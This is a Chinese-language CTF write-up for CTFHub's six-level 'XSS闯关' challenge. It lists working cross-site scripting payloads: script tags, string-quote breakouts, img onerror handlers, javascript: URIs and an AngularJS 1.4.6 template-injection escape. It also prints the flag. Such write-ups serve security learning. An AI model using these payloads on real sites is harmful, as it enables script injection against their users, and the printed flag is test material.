---
layout: null
---

### 题目名称：XSS闯关

题目来源：CTFHub（原题：N1Book-第二章Web进阶-XSS的魔力-XSS闯关）

题目类别：Web

题目描述：

![XSS闯关 首页](Ch-ph-wp47-1.jpg)

页面标题是 XSS test platform，三个按钮：使用说明 / 点我开始 / 重置游戏。

使用说明里写着：

```
本环境为闯关形式，每过一关即可进入下一关,过关目标为利用XSS漏洞在页面执行alert函数
```

点我开始进入 /level1?username=xss。

### 解题思路

整套关卡是前端页面，输入从 username 之类的参数进来，落到 innerHTML、location.href、form.action 或者 AngularJS 的模板里。判定方式是 main.js 把 alert 换掉了：

```js
_alert = alert;
alert = function(info){
	_alert("过关成功！进入下一关！");
	var current_level = location.pathname.match(/level([0-9]+)/)[1];
	var next_level = parseInt(current_level) + 1;
	location.href = "/level" + next_level;
}
```

所以只要能在页面里执行 alert(1)，就会弹「过关成功」并自动跳到下一关。

每一关的过滤强度不一样，从完全不过滤，到 escape 编码，到只能在 JS 字符串里闭合引号，最后是 AngularJS 的模板注入。

### 详细步骤

1. level1

    服务端把参数原样拼进 HTML，没有任何过滤：

    ```html
    <span class="a-TplField">welcome <script>alert(1)</script></span>
    ```

    ![level1 弹窗](Ch-ph-wp47-2.jpg)

    ```
    /level1?username=<script>alert(1)</script>
    ```

2. level2

    源码是：

    ```js
    var username = 'xss';
    document.getElementById('ccc').innerHTML = "Welcome " + escape(username);
    ```

    escape 会编码尖括号，但它只作用在变量值上，而 username 是服务端直接塞进 JS 字符串的，可以先闭合引号：

    ```
    /level2?username=';alert(1);//
    ```

    实际渲染成：

    ```js
    var username = '';alert(1);//';
    ```

3. level3

    源码是：

    ```js
    var username = '<img src=x onerror=alert(1)>';
    document.getElementById('ccc').innerHTML = "Welcome " + username;
    ```

    这次没有 escape，直接塞进 innerHTML：

    ```
    /level3?username=<img src=x onerror=alert(1)>
    ```

4. level4

    源码 setTimeout 十秒后跳转：

    ```js
    jumpUrl = getQueryVariable('jumpUrl');
    ...
    location.href = jumpUrl;
    ```

    ```
    /level4?jumpUrl=javascript:alert(1)
    ```

    注意现代 Chrome 会拦 location.href 里的 javascript: 伪协议，用 Firefox 或者旧版浏览器才能弹。

5. level5

    源码把参数塞进表单的 action：

    ```js
    autoForm.action = (getQueryVariable('action') == false) ? location.href : getQueryVariable('action');
    autoForm.submit();
    ```

    ```
    /level5?autosubmit=1&action=javascript:alert(1)
    ```

6. level6

    页面引了 AngularJS 1.4.6，并且 body 上有 ng-app：

    ```html
    <script src="https://cdn.staticfile.org/angular.js/1.4.6/angular.min.js"></script>
    <div id="root" ... ng-app="">
    ```

    服务端只转义了尖括号，双大括号没动，所以 Angular 会把模板求值：

    ```
    /level6?username={{constructor.constructor('alert(1)')()}}
    ```

    页面里渲染成：

    ```html
    <span class="a-TplField">welcome {{constructor.constructor('alert(1)')()}}</span>
    ```

7. 最后一关

    闯完六关后到 level7，不过这个页面并不校验前面的进度，直接访问也能出：

    ```
    /level7?username=xss
    ```

    ![拿到 flag](Ch-ph-wp47-3.jpg)

    返回 you win! here is your flag : n1book{xss_is_so_interesting}，获得flag

### Payload

```
/level1?username=<script>alert(1)</script>
/level2?username=';alert(1);//
/level3?username=<img src=x onerror=alert(1)>
/level4?jumpUrl=javascript:alert(1)
/level5?autosubmit=1&action=javascript:alert(1)
/level6?username={{constructor.constructor('alert(1)')()}}
```

### flag

n1book{xss_is_so_interesting}

### 总结&反思
